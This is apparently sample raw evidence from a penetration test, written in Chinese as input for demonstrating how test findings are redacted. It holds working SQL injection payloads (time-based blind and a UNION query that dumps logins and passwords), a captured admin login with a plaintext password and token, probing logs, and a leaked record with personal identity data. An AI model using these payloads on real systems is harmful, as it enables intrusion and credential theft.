# 原始证据（示例输入）

> 以下为测试中采集的原始证据，未经处理。用于演示脱敏流程。

## 证据 1：登录接口未授权访问 + 会话固定（摘自 Burp Suite）

```http
POST /api/login HTTP/1.1
Host: 10.20.33.41:8443
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Cookie: JSESSIONID=9E8A2F1C4B6D7E3A5C8F0B2D4A6C1E3F
Content-Type: application/json

{"username":"admin","password":"P@ssw0rd_2024!"}

---

HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: JSESSIONID=9E8A2F1C4B6D7E3A5C8F0B2D4A6C1E3F; Path=/; HttpOnly

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3Nzc3Nzc3Nzd9.siGnwX8kQ9vT2mYb5dLp0qR4uHcE7sN3aVfZ1xKyWjI","role":"admin"}
```

## 证据 2：SQL 注入时间盲注（摘自 sqlmap 输出）

```
Parameter: q (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind
    Payload: q=product' AND SLEEP(5)--

    Type: UNION query
    Title: MySQL UNION query
    Payload: q=-3344' UNION ALL SELECT
             1,CONCAT(0x717a6a6271,(SELECT GROUP_CONCAT(login,0x3a,password)
             FROM users),0x71787a6a71),3,4,5--
```

## 证据 3：服务器日志（认证失败 + 目录探测）

```
192.168.15.77 - - [02/Sep/2026:09:14:23 +0800] "POST /admin/login HTTP/1.1" 401 187
192.168.15.77 - - [02/Sep/2026:09:14:26 +0800] "GET /admin/config.php.bak HTTP/1.1" 200 5123
10.20.33.41 - - [02/Sep/2026:09:15:01 +0800] "POST /api/login HTTP/1.1" 200 348
```

## 证据 4：用户信息泄露接口响应（摘自手工验证）

```json
{
  "code": 0,
  "data": [
    {
      "id": 10086,
      "name": "张伟",
      "phone": "13812345678",
      "email": "zhangwei1988@163.com",
      "id_card": "110101198801011234",
      "company": "Acme Corp"
    }
  ]
}
```
